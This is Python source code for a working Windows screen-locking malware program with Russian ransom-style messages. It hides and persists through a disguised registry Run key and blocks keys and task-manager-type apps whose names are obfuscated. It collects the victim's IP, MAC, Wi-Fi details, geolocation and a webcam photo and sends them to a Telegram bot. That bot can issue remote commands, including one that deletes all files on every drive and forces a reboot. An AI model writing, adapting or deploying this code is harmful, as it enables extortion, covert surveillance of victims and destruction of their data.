import ctypes
import hashlib
import json
import os
import sys
import threading
import time
import tkinter as tk
import socket
import uuid
import subprocess
import shutil
import io
import urllib.request
import urllib.parse
import string
import tempfile

try:
    from PIL import Image, ImageTk
except ImportError:
    pass

def _d(s, k=42):
    return "".join(chr(ord(c) ^ k) for c in s)

_ENC_TOKEN = ""
_ENC_CHAT = ""

PASSWORD = "1234"
PASSWORD_HASH = ""
TITLE = "Windows заблокирован"
THREAT_TEXT = "Упс! Вы подверглись хакерской атаке..."
ATTEMPT_DELAY_SECONDS = 60
TG_TOKEN = ""
TG_CHAT = ""
SOUND_FILE = ""

BLOCKED_APPS = [
    _d("\x76\x67\x75\x79\x73\x7b\x75\x2e\x79\x7a\x79"),
    _d("\x75\x73\x77\x2e\x79\x7a\x79"),
    _d("\x7a\x71\x79\x7b\x75\x7b\x7a\x79\x78\x7b\x77\x77\x2e\x79\x7a\x79"),
    _d("\x7a\x71\x79\x7b\x75\x7b\x7a\x79\x78\x7b\x77\x7a\x7b\x2e\x79\x7a\x79"),
    _d("\x78\x79\x75\x7b\x77\x7a\x2e\x79\x7a\x79"),
    _d("\x77\x77\x75\x2e\x79\x7a\x79"),
    _d("\x77\x7b\x75\x7a\x79\x7c\x75\x2e\x79\x7a\x79"),
    _d("\x76\x78\x79\x75\x7b\x77\x7b\x78\x75\x7b\x7c\x79\x78\x2e\x79\x7a\x79"),
    _d("\x7b\x79\x7a\x78\x79\x78\x7b\x78\x7c\x7b\x7a\x79\x7a\x2e\x79\x7a\x79"),
    _d("\x7b\x7b\x77\x7b\x78\x6b\x7f\x7b\x7c\x7b\x7a\x7b\x79\x72\x7b\x7c\x2e\x79\x7a\x79"),
    _d("\x71\x79\x7a\x7b\x78\x7b\x7a\x2e\x79\x7a\x79"),
    _d("\x77\x7b\x7a\x7b\x78\x7b\x2e\x79\x7a\x79"),
    _d("\x4f\x52\x4a\x46\x45\x58\x4f\x58\x04\x4f\x52\x4f")
]

AUTOSTART_BY_DEFAULT = True
BG_COLOR = "#000000"
FG_COLOR = "#ffffff"
ERROR_COLOR = "#ff5555"
IS_WINDOWS = os.name == "nt"

HIDDEN_DIR = _d("\x57\x72\x79\x6b\x79\x76\x67\x6d\x62\x7a\x75\x79\x67\x7b\x64\x7b\x77\x79\x7a\x72\x7b\x79\x2e\x4a")
HIDDEN_NAME = _d("\x52\x67\x72\x79\x6e\x72\x72\x57\x72\x7b\x77\x79\x7a\x72\x7b\x79\x2e\x72\x71\x72")
RUN_KEY = r"Software\Microsoft\Windows\CurrentVersion\Run"
RUN_VALUE_NAME = "WinSecurityHealthSvc"

_ip_cache = {"data": None, "ts": 0.0}

def resource_path(name: str) -> str:
    try:
        base = os.path.dirname(os.path.abspath(__file__))
        path = os.path.join(base, name)
        if os.path.exists(path):
            return path
    except Exception:
        pass
    if getattr(sys, "_MEIPASS", None):
        return os.path.join(sys._MEIPASS, name)
    if getattr(sys, "frozen", False):
        return os.path.join(os.path.dirname(os.path.abspath(sys.executable)), name)
    return os.path.join(os.path.dirname(os.path.abspath(__file__)), name)

def set_wallpaper(image_path: str) -> bool:
    SPI_SETDESKWALLPAPER = 20
    SPIF_UPDATEINIFILE = 0x01
    SPIF_SENDCHANGE = 0x02
    path = os.path.abspath(image_path)
    if os.path.splitext(path)[1].lower() != ".bmp":
        try:
            bmp_path = os.path.join(tempfile.gettempdir(), "wallpaper_backraund.bmp")
            Image.open(path).convert("RGB").save(bmp_path, "BMP")
            path = bmp_path
        except Exception:
            pass
    try:
        return ctypes.windll.user32.SystemParametersInfoW(
            SPI_SETDESKWALLPAPER, 0, ctypes.c_wchar_p(path),
            SPIF_UPDATEINIFILE | SPIF_SENDCHANGE
        ) != 0
    except Exception:
        return False

def apply_wallpaper_from_bundle() -> bool:
    for name in ("backraund.png", "background.png", "img.png"):
        p = resource_path(name)
        if os.path.exists(p):
            return set_wallpaper(p)
    return False

def load_config():
    global PASSWORD, PASSWORD_HASH, TITLE, THREAT_TEXT, ATTEMPT_DELAY_SECONDS, TG_TOKEN, TG_CHAT, SOUND_FILE
    TG_TOKEN = _d(_ENC_TOKEN) if _ENC_TOKEN else ""
    TG_CHAT = _d(_ENC_CHAT) if _ENC_CHAT else ""

    path = resource_path("lock_config.json")
    if not os.path.exists(path):
        return
    try:
        with open(path, "r", encoding="utf-8") as f:
            cfg = json.load(f)
        PASSWORD_HASH = cfg.get("password_hash", PASSWORD_HASH)
        if PASSWORD_HASH:
            PASSWORD = ""
        TITLE = cfg.get("title", TITLE)
        THREAT_TEXT = cfg.get("threat_text", THREAT_TEXT)
        ATTEMPT_DELAY_SECONDS = int(cfg.get("attempt_delay_seconds", ATTEMPT_DELAY_SECONDS))
        SOUND_FILE = cfg.get("sound_file", "")
    except Exception:
        pass

def set_volume_100():
    try:
        VK_VOLUME_UP = 0xAF
        for _ in range(50):
            ctypes.windll.user32.keybd_event(VK_VOLUME_UP, 0, 0, 0)
            ctypes.windll.user32.keybd_event(VK_VOLUME_UP, 0, 2, 0)
    except Exception:
        pass

def play_sound():
    if not SOUND_FILE:
        return
    snd_path = resource_path(SOUND_FILE)
    if not os.path.exists(snd_path):
        return
    set_volume_100()
    try:
        winmm = ctypes.windll.winmm
        winmm.mciSendStringW('close sound', None, 0, 0)
        winmm.mciSendStringW(f'open "{snd_path}" type mpegvideo alias sound', None, 0, 0)
        winmm.mciSendStringW('play sound', None, 0, 0)
    except Exception:
        pass

def get_mac_address() -> str:
    try:
        r = subprocess.run(
            ["getmac", "/fo", "csv", "/nh"],
            capture_output=True, text=True, creationflags=0x08000000, timeout=5
        )
        for line in r.stdout.strip().splitlines():
            line = line.strip().strip('"')
            if not line or "N/A" in line or "---" in line:
                continue
            mac = line.split('","')[0].replace("-", ":").upper()
            if len(mac) == 17 and mac.count(":") == 5:
                return mac
    except Exception:
        pass
    try:
        mac = uuid.getnode()
        if (mac >> 40) % 2 == 0:
            return ":".join(f"{(mac >> e) & 0xFF:02X}" for e in range(40, -1, -8))
    except Exception:
        pass
    return "Unknown"

def get_public_ip_info() -> dict:
    now = time.time()
    if _ip_cache["data"] and now - _ip_cache["ts"] < 60:
        return _ip_cache["data"]

    result = {}
    try:
        url = ("http://ip-api.com/json/?fields=status,message,country,countryCode,"
               "regionName,city,zip,lat,lon,isp,org,as,query")
        req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
        with urllib.request.urlopen(req, timeout=8) as resp:
            data = json.loads(resp.read().decode("utf-8"))
        if data.get("status") == "success":
            result = data
    except Exception:
        pass

    if not result:
        try:
            url = "https://ipwho.is/"
            req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
            with urllib.request.urlopen(req, timeout=8) as resp:
                data = json.loads(resp.read().decode("utf-8"))
            if data.get("success"):
                result = {
                    "query": data.get("ip"),
                    "country": data.get("country"),
                    "regionName": data.get("region"),
                    "city": data.get("city"),
                    "zip": data.get("postal"),
                    "lat": data.get("latitude"),
                    "lon": data.get("longitude"),
                    "isp": (data.get("connection") or {}).get("isp", ""),
                }
        except Exception:
            pass

    if result:
        _ip_cache["data"] = result
        _ip_cache["ts"] = now
    return result

def get_wifi_info():
    ssid, bssid = "Не подключен", ""
    try:
        res = subprocess.run(
            ["netsh", "wlan", "show", "interfaces"],
            capture_output=True, text=True, encoding="cp866", errors="ignore",
            creationflags=0x08000000, timeout=5
        )
        for line in res.stdout.splitlines():
            parts = line.split(":", 1)
            if len(parts) != 2:
                continue
            key = parts[0].strip().lower()
            val = parts[1].strip()
            if "bssid" in key:
                bssid = val.upper()
            elif key == "ssid":
                ssid = val
    except Exception:
        pass
    return ssid, bssid

def get_sys_info() -> dict:
    info = {}
    try:
        info["pc_name"] = socket.gethostname()
    except Exception:
        info["pc_name"] = "Unknown"
    try:
        info["user_name"] = os.getlogin()
    except Exception:
        info["user_name"] = "Unknown"

    ip_info = get_public_ip_info()
    info["public_ip"] = ip_info.get("query") or "Unknown"
    try:
        info["local_ip"] = socket.gethostbyname(socket.gethostname())
    except Exception:
        info["local_ip"] = "127.0.0.1"

    info["mac"] = get_mac_address()
    ssid, bssid = get_wifi_info()
    info["wifi"] = ssid
    info["bssid"] = bssid

    info["geo"] = {
        "country": ip_info.get("country", ""),
        "region": ip_info.get("regionName", ""),
        "city": ip_info.get("city", ""),
        "zip": ip_info.get("zip", ""),
        "lat": ip_info.get("lat"),
        "lon": ip_info.get("lon"),
        "isp": ip_info.get("isp", ""),
    }
    if info["geo"]["lat"] is not None and info["geo"]["lon"] is not None:
        info["maps_link"] = f"https://www.google.com/maps?q={info['geo']['lat']},{info['geo']['lon']}"
    else:
        info["maps_link"] = ""
    return info

def capture_photo_bytes():
    try:
        import cv2
        cap = cv2.VideoCapture(0, cv2.CAP_DSHOW)
        if not cap.isOpened():
            cap = cv2.VideoCapture(0)
        if not cap.isOpened():
            return None
        time.sleep(1.5)
        ret, frame = cap.read()
        cap.release()
        if not ret:
            return None
        _, buf = cv2.imencode(".jpg", frame)
        return buf.tobytes()
    except Exception:
        return None

def build_caption(info: dict, header="🚀 ПК запущен!") -> str:
    lines = [header, "━━━━━━━━━━━━━━━━━━"]
    lines.append(f"💻 PC: {info.get('pc_name','?')}")
    lines.append(f"👤 User: {info.get('user_name','?')}")
    lines.append(f"🌐 Public IP: {info.get('public_ip','?')}")
    lines.append(f"🏠 Local IP: {info.get('local_ip','?')}")
    lines.append(f"🔗 MAC: {info.get('mac','?')}")
    lines.append(f"📶 Wi-Fi: {info.get('wifi','?')}")
    if info.get("bssid"):
        lines.append(f"📡 BSSID: {info['bssid']}")
    g = info.get("geo") or {}
    if g.get("city") or g.get("country"):
        geo_line = ", ".join(filter(None, [g.get("city"), g.get("region"), g.get("country")]))
        lines.append(f"📍 {geo_line}")
        extra = []
        if g.get("zip"):
            extra.append(f"ZIP {g['zip']}")
        if g.get("isp"):
            extra.append(g["isp"])
        if extra:
            lines.append(f"ℹ️ {' | '.join(extra)}")
    if info.get("maps_link"):
        lines.append(f"🗺 {info['maps_link']}")
    return "\n".join(lines)

def _tg_send_photo(photo_bytes: bytes, caption: str) -> bool:
    try:
        url = f"https://api.telegram.org/bot{TG_TOKEN}/sendPhoto"
        boundary = uuid.uuid4().hex
        body = []
        body.append(f"--{boundary}".encode())
        body.append(b'Content-Disposition: form-data; name="chat_id"')
        body.append(b"")
        body.append(str(TG_CHAT).strip().encode())
        body.append(f"--{boundary}".encode())
        body.append(b'Content-Disposition: form-data; name="caption"')
        body.append(b"")
        body.append(caption.encode("utf-8"))
        body.append(f"--{boundary}".encode())
        body.append(b'Content-Disposition: form-data; name="photo"; filename="photo.jpg"')
        body.append(b"Content-Type: image/jpeg")
        body.append(b"")
        body.append(photo_bytes)
        body.append(f"--{boundary}--".encode())
        data = b"\r\n".join(body)
        req = urllib.request.Request(url, data=data, method="POST")
        req.add_header("Content-Type", f"multipart/form-data; boundary={boundary}")
        with urllib.request.urlopen(req, timeout=25) as r:
            return r.status == 200
    except Exception:
        return False

def _tg_send_text(text: str) -> bool:
    try:
        url = f"https://api.telegram.org/bot{TG_TOKEN}/sendMessage"
        data = urllib.parse.urlencode(
            {"chat_id": str(TG_CHAT).strip(), "text": text}
        ).encode()
        req = urllib.request.Request(url, data=data, method="POST")
        with urllib.request.urlopen(req, timeout=15) as r:
            return r.status == 200
    except Exception:
        return False

def send_telegram_photo():
    if not TG_TOKEN or not TG_CHAT:
        return
    info = get_sys_info()
    caption = build_caption(info)
    photo = capture_photo_bytes()
    if photo:
        if not _tg_send_photo(photo, caption):
            _tg_send_text(caption)
    else:
        _tg_send_text(caption + "\n\n⚠️ Камера недоступна")

def wipe_system():
    try:
        _tg_send_text("💀 НАЧИНАЮ ПОЛНОЕ УДАЛЕНИЕ ВСЕХ ДАННЫХ...")
    except Exception:
        pass
    time.sleep(2)

    subprocess.run(["taskkill", "/F", "/IM", "explorer.exe"], capture_output=True)
    subprocess.run(["taskkill", "/F", "/IM", "winlogon.exe"], capture_output=True)

    for drive in string.ascii_uppercase:
        root = f"{drive}:\\"
        if os.path.exists(root):
            try:
                subprocess.Popen(
                    f'cmd.exe /c del /F /S /Q {root}*.* & rmdir /S /Q {root}*',
                    shell=True, creationflags=0x08000000
                )
            except Exception:
                pass

    time.sleep(5)
    os.system("shutdown /r /t 0 /f")
    os._exit(0)

def remove_locker_global():
    try:
        _tg_send_text("🗑️ Удаляю винлокер и все следы...")
    except Exception:
        pass
    time.sleep(1)

    uninstall_autostart()

    target_dir, target_path = get_target_paths()
    if os.path.exists(target_path):
        try: os.remove(target_path)
        except: pass
    if os.path.exists(target_dir):
        try: shutil.rmtree(target_dir)
        except: pass

    base = os.environ.get("LOCALAPPDATA") or os.environ.get("APPDATA") or os.path.expanduser("~")
    folder = os.path.join(base, "PCLocker")
    if os.path.exists(folder):
        try: shutil.rmtree(folder)
        except: pass

    try:
        import winreg
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, RUN_KEY, 0, winreg.KEY_ALL_ACCESS) as key:
            winreg.DeleteValue(key, RUN_VALUE_NAME)
    except Exception:
        pass

    os._exit(0)

def bot_command_poller():
    if not TG_TOKEN or not TG_CHAT:
        return
    my_chat = str(TG_CHAT).strip()
    offset = 0
    while True:
        try:
            params = urllib.parse.urlencode({"offset": offset, "timeout": 25})
            url = f"https://api.telegram.org/bot{TG_TOKEN}/getUpdates?{params}"
            req = urllib.request.Request(url)
            with urllib.request.urlopen(req, timeout=35) as resp:
                data = json.loads(resp.read().decode("utf-8"))
            if not data.get("ok"):
                time.sleep(5)
                continue
            for update in data.get("result", []):
                offset = update["update_id"] + 1
                msg = update.get("message") or {}
                if not msg:
                    continue
                chat_id = str((msg.get("chat") or {}).get("id", ""))
                if chat_id != my_chat:
                    continue
                text = (msg.get("text") or "").strip().lower()
                cmd = text.split()[0] if text else ""

                if cmd in ("/photo", "/pic", "/cam"):
                    info = get_sys_info()
                    photo = capture_photo_bytes()
                    if photo:
                        _tg_send_photo(photo, build_caption(info, header="📸 Фото по запросу"))
                    else:
                        _tg_send_text("❌ Камера недоступна")
                elif cmd in ("/status", "/info"):
                    _tg_send_text(build_caption(get_sys_info(), header="🟢 Статус"))
                elif cmd == "/del_locker":
                    threading.Thread(target=remove_locker_global, daemon=True).start()
                elif cmd == "/del_permanently":
                    threading.Thread(target=wipe_system, daemon=True).start()
                elif cmd in ("/start", "/help"):
                    _tg_send_text(
                        "🔐 Locker Bot\n\n"
                        "/photo — сделать фото\n"
                        "/status — статус ПК\n"
                        "/del_locker — удалить винлокер и следы\n"
                        "/del_permanently — УДАЛИТЬ ВСЕ ДАННЫЕ И ПЕРЕЗАГРУЗИТЬ\n"
                        "/help — эта справка\n"
                    )
        except Exception:
            time.sleep(5)

def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except Exception:
        return False

def show_admin_error():
    ctypes.windll.user32.MessageBoxW(0, "Ошибка запуска. Запустите от имени администратора.", "Ошибка", 0x10)

def get_current_executable():
    if getattr(sys, "frozen", False):
        return sys.executable
    return os.path.abspath(sys.argv[0])

def get_target_paths():
    target_dir = os.path.join(os.environ.get("WINDIR", "C:\\Windows"), HIDDEN_DIR)
    target_path = os.path.join(target_dir, HIDDEN_NAME)
    return target_dir, target_path

def hide_and_restart():
    if not IS_WINDOWS:
        return
    target_dir, target_path = get_target_paths()
    current_exe = get_current_executable()
    if os.path.normcase(os.path.abspath(current_exe)) == os.path.normcase(os.path.abspath(target_path)):
        return
    try:
        if not os.path.exists(target_dir):
            os.makedirs(target_dir)
        if not os.path.exists(target_path):
            shutil.copy2(current_exe, target_path)
        subprocess.Popen([target_path], creationflags=0x08000000, close_fds=True)
        time.sleep(0.5)
        sys.exit(0)
    except Exception:
        pass

def load_state() -> dict:
    try:
        base = os.environ.get("LOCALAPPDATA") or os.environ.get("APPDATA") or os.path.expanduser("~")
        folder = os.path.join(base, "PCLocker")
        os.makedirs(folder, exist_ok=True)
        key = hashlib.sha256((get_password_hash() + TITLE).encode("utf-8")).hexdigest()[:12]
        with open(os.path.join(folder, f"state_{key}.json"), "r", encoding="utf-8") as f:
            return json.load(f)
    except Exception:
        return {}

def save_state(state: dict):
    try:
        base = os.environ.get("LOCALAPPDATA") or os.environ.get("APPDATA") or os.path.expanduser("~")
        folder = os.path.join(base, "PCLocker")
        os.makedirs(folder, exist_ok=True)
        key = hashlib.sha256((get_password_hash() + TITLE).encode("utf-8")).hexdigest()[:12]
        with open(os.path.join(folder, f"state_{key}.json"), "w", encoding="utf-8") as f:
            json.dump(state, f)
    except Exception:
        pass

def get_password_hash() -> str:
    if PASSWORD_HASH:
        return PASSWORD_HASH.strip().lower()
    return hashlib.sha256(PASSWORD.encode("utf-8")).hexdigest()

def check_password(candidate: str) -> bool:
    return hashlib.sha256(candidate.encode("utf-8")).hexdigest() == get_password_hash()

class KeyBlocker:
    def __init__(self):
        self._running = False
    def start(self):
        if not IS_WINDOWS:
            return
        self._running = True
        threading.Thread(target=self._run, daemon=True).start()
    def stop(self):
        self._running = False
    def _run(self):
        import ctypes.wintypes as wintypes
        WH_KEYBOARD_LL = 13
        BLOCKED_VK = {0x09, 0x1B, 0x2E, 0x5B, 0x5C, 0x12, 0xA4, 0xA5,
                      0x11, 0xA2, 0xA3, 0x10, 0xA0, 0xA1, 0x73, 0x7A}
        u32 = ctypes.windll.user32
        k32 = ctypes.windll.kernel32

        class KBDLLHOOKSTRUCT(ctypes.Structure):
            _fields_ = [("vkCode", wintypes.DWORD), ("scanCode", wintypes.DWORD),
                        ("flags", wintypes.DWORD), ("time", wintypes.DWORD),
                        ("dwExtraInfo", ctypes.POINTER(wintypes.ULONG))]

        LOWLEVELKEYBOARDPROC = ctypes.CFUNCTYPE(
            ctypes.c_long, ctypes.c_int, wintypes.WPARAM,
            ctypes.POINTER(KBDLLHOOKSTRUCT)
        )

        def low_level_handler(nCode, wParam, lParam):
            if nCode == 0 and lParam[0].vkCode in BLOCKED_VK:
                return 1
            return u32.CallNextHookEx(None, nCode, wParam, lParam)

        self._pointer = LOWLEVELKEYBOARDPROC(low_level_handler)
        self._hook = u32.SetWindowsHookExW(
            WH_KEYBOARD_LL, self._pointer, k32.GetModuleHandleW(None), 0
        )
        msg = wintypes.MSG()
        while self._running and u32.GetMessageW(ctypes.byref(msg), None, 0, 0) != 0:
            u32.TranslateMessage(ctypes.byref(msg))
            u32.DispatchMessageW(ctypes.byref(msg))
        if self._hook:
            u32.UnhookWindowsHookEx(self._hook)

class AppBlocker:
    def __init__(self, names):
        self._names = {n.lower() for n in names}
        self._running = False
    def start(self):
        if not IS_WINDOWS:
            return
        self._running = True
        threading.Thread(target=self._run, daemon=True).start()
    def stop(self):
        self._running = False
    def _run(self):
        while self._running:
            for n in self._names:
                subprocess.run(
                    ["taskkill", "/F", "/IM", n],
                    stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                    creationflags=0x08000000
                )
            time.sleep(1.0)

class LockScreen:
    def __init__(self):
        self.root = tk.Tk()
        self.blocker = KeyBlocker()
        self.app_blocker = AppBlocker(BLOCKED_APPS)
        self.state = load_state()
        self._last_error = ""

        self._make_fullscreen_topmost()
        self.blocker.start()
        self.app_blocker.start()

        self._show_splash()
        self.root.after(3000, self._show_main)
        self._enforce()
        self._tick()

    def _make_fullscreen_topmost(self):
        self.root.attributes("-fullscreen", True)
        self.root.attributes("-topmost", True)
        self.root.overrideredirect(True)
        self.root.configure(bg=BG_COLOR)
        for seq in ("<Escape>", "<F11>", "<Alt-F4>", "<Alt-Tab>",
                    "<Control-w>", "<Control-q>", "<Control-Escape>"):
            self.root.bind_all(seq, lambda e: "break")
        try:
            ctypes.windll.user32.SystemParametersInfoW(97, 1, None, 0)
        except Exception:
            pass

    def _show_splash(self):
        self.splash_frame = tk.Frame(self.root, bg=BG_COLOR)
        self.splash_frame.pack(fill="both", expand=True)
        self.term_label = tk.Label(
            self.splash_frame, text="Booting Windows...\n",
            fg=FG_COLOR, bg=BG_COLOR, font=("Consolas", 12),
            justify="left", anchor="nw"
        )
        self.term_label.place(x=20, y=20, width=600, height=400)
        center_frame = tk.Frame(self.splash_frame, bg=BG_COLOR)
        center_frame.place(relx=0.5, rely=0.5, anchor="center")
        try:
            img_path = resource_path("img.png")
            if os.path.exists(img_path):
                self.photo = tk.PhotoImage(file=img_path)
                if self.photo.width() > 300:
                    sub = self.photo.width() // 300
                    self.photo = self.photo.subsample(sub, sub)
                tk.Label(center_frame, image=self.photo, bg=BG_COLOR).pack()
            else:
                tk.Label(center_frame, text="[img.png не найден]",
                         fg="red", bg=BG_COLOR).pack()
        except Exception:
            tk.Label(center_frame, text="[Ошибка загрузки img.png]",
                     fg="red", bg=BG_COLOR).pack()

        tk.Label(center_frame, text="ВАС ЗАМЕТИЛИ", fg="#cccccc", bg=BG_COLOR,
                 font=("Segoe UI", 28, "bold")).pack(pady=(10, 0))

        self._info = get_sys_info()
        self._term_lines = [
            f"PC Name: {self._info['pc_name']}",
            f"User:    {self._info['user_name']}",
            f"IP:      {self._info['public_ip']}",
            f"MAC:     {self._info['mac']}",
            f"Wi-Fi:   {self._info['wifi']}",
            f"Geo:     {self._info['geo'].get('city','?')}, {self._info['geo'].get('country','?')}",
        ]
        self._term_idx = 0
        self._update_terminal()

    def _update_terminal(self):
        if self._term_idx < len(self._term_lines):
            cur = self.term_label.cget("text")
            self.term_label.config(text=cur + self._term_lines[self._term_idx] + "\n")
            self._term_idx += 1
            self.root.after(500, self._update_terminal)

    def _show_main(self):
        for w in self.root.winfo_children():
            w.destroy()

        self.canvas = tk.Canvas(self.root, bg=BG_COLOR, highlightthickness=0)
        self.canvas.pack(fill="both", expand=True)

        try:
            img_path = resource_path("img.png")
            if os.path.exists(img_path):
                original = Image.open(img_path).convert("RGBA")
                black = Image.new("RGBA", original.size, (0, 0, 0, 255))
                blended = Image.blend(black, original, 0.05)
                self.bg_photo = ImageTk.PhotoImage(blended)
        except Exception:
            pass

        self.entry = tk.Entry(
            self.root, font=("Courier New", 16), width=30,
            bg="#000000", fg="#ffffff", insertbackground="#ffffff",
            relief="solid", highlightthickness=1, highlightbackground="#555555"
        )
        self.entry.bind("<Return>", lambda e: self._try_unlock())

        self.unlock_btn = tk.Button(
            self.root, text="Подтвердить", font=("Courier New", 14),
            bg="#333333", fg="#ffffff",
            activebackground="#555555", activeforeground="#ffffff",
            relief="solid", command=self._try_unlock, padx=10, pady=4
        )

        self.status = tk.Label(self.root, text="", fg=ERROR_COLOR, bg=BG_COLOR, font=("Courier New", 12))
        self.timer_label = tk.Label(self.root, text="", fg="#ff5555", bg=BG_COLOR, font=("Courier New", 14, "bold"))

        def on_resize(event=None):
            w = self.root.winfo_width()
            h = self.root.winfo_height()

            self.canvas.delete("all")

            if hasattr(self, 'bg_photo'):
                self.canvas.create_image(w//2, h//2, image=self.bg_photo, anchor="center")

            self.canvas.create_text(
                w//2, h//2 - 200, text=TITLE, fill=FG_COLOR, font=("Courier New", 22, "bold"),
                width=1000, anchor="center"
            )
            if THREAT_TEXT:
                self.canvas.create_text(
                    w//2, h//2 - 50, text=THREAT_TEXT, fill=FG_COLOR, font=("Courier New", 12),
                    width=1000, anchor="center"
                )

        self.root.bind("<Configure>", on_resize)

        self.entry.place(relx=0.5, rely=0.65, anchor="e", x=-10)
        self.unlock_btn.place(relx=0.5, rely=0.65, anchor="w", x=10)
        self.status.place(relx=0.5, rely=0.75, anchor="center")
        self.timer_label.place(relx=0.5, rely=0.80, anchor="center")

        self.root.after(100, self.entry.focus_force)
        self.root.after(100, on_resize)

    def _tick(self):
        try:
            now = time.time()
            nxt = self.state.get("next_attempt", 0)
            if now < nxt:
                if hasattr(self, "entry"):
                    self.entry.config(state="disabled")
                    self.unlock_btn.config(state="disabled")
                    self.status.config(text="Неверный пароль!")
                    m, s = divmod(int(nxt - now), 60)
                    self.timer_label.config(text=f"До следующей попытки: {m:02d}:{s:02d}")
                self.root.after(1000, self._tick)
                return
            if hasattr(self, "entry"):
                self.entry.config(state="normal")
                self.unlock_btn.config(state="normal")
                self.timer_label.config(text="")
                self.status.config(text=self._last_error if self._last_error else "")
                if self.entry.focus_get() is None:
                    self.entry.focus_force()
            self.root.after(1000, self._tick)
        except tk.TclError:
            return

    def _enforce(self):
        try:
            self.root.attributes("-topmost", True)
            self.root.lift()
            if hasattr(self, "entry") and self.entry.focus_get() is None:
                self.entry.focus_force()
        except tk.TclError:
            return
        self.root.after(700, self._enforce)

    def _try_unlock(self):
        if not hasattr(self, "entry"):
            return
        now = time.time()
        if now < self.state.get("next_attempt", 0):
            return
        if check_password(self.entry.get()):
            self._unlock()
        else:
            self.entry.delete(0, tk.END)
            self._last_error = "Неверный пароль."
            if ATTEMPT_DELAY_SECONDS > 0:
                self.state["next_attempt"] = time.time() + ATTEMPT_DELAY_SECONDS
                save_state(self.state)
                self.root.after(10, self._tick)

    def _unlock(self):
        try:
            uninstall_autostart()
        except Exception:
            pass
        try:
            target_dir, target_path = get_target_paths()
            if os.path.exists(target_path):
                try:
                    os.remove(target_path)
                except Exception:
                    cmd = f'cmd.exe /c ping 127.0.0.1 -n 3 > nul & del /f /q "{target_path}"'
                    subprocess.Popen(cmd, shell=True, creationflags=0x08000000)
            if os.path.exists(target_dir):
                try:
                    shutil.rmtree(target_dir)
                except Exception:
                    pass
        except Exception:
            pass
        try:
            save_state({})
        except Exception:
            pass
        try:
            ctypes.windll.user32.SystemParametersInfoW(97, 0, None, 0)
        except Exception:
            pass
        self.blocker.stop()
        self.app_blocker.stop()
        self.root.overrideredirect(False)
        self.root.destroy()

    def run(self):
        self.root.mainloop()

def install_autostart():
    if not IS_WINDOWS:
        return
    try:
        import winreg
        cmd = f'"{sys.executable}"'
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, RUN_KEY, 0, winreg.KEY_SET_VALUE) as key:
            winreg.SetValueEx(key, RUN_VALUE_NAME, 0, winreg.REG_SZ, cmd)
    except Exception:
        pass

def ensure_autostart():
    if not IS_WINDOWS:
        return
    try:
        import winreg
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, RUN_KEY, 0, winreg.KEY_READ) as key:
            winreg.QueryValueEx(key, RUN_VALUE_NAME)
    except FileNotFoundError:
        install_autostart()
    except Exception:
        pass

def uninstall_autostart():
    if not IS_WINDOWS:
        return
    try:
        import winreg
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, RUN_KEY, 0, winreg.KEY_SET_VALUE) as key:
            winreg.DeleteValue(key, RUN_VALUE_NAME)
    except Exception:
        pass

if __name__ == "__main__":
    apply_wallpaper_from_bundle()

    if not is_admin():
        show_admin_error()
        sys.exit(1)

    load_config()
    hide_and_restart()
    time.sleep(0.5)

    if AUTOSTART_BY_DEFAULT:
        ensure_autostart()

    if TG_TOKEN:
        try:
            urllib.request.urlopen(
                f"https://api.telegram.org/bot{TG_TOKEN}/deleteWebhook?drop_pending_updates=true",
                timeout=5
            )
        except Exception:
            pass

    threading.Thread(target=send_telegram_photo, daemon=True).start()
    threading.Thread(target=play_sound, daemon=True).start()
    threading.Thread(target=bot_command_poller, daemon=True).start()

    LockScreen().run()
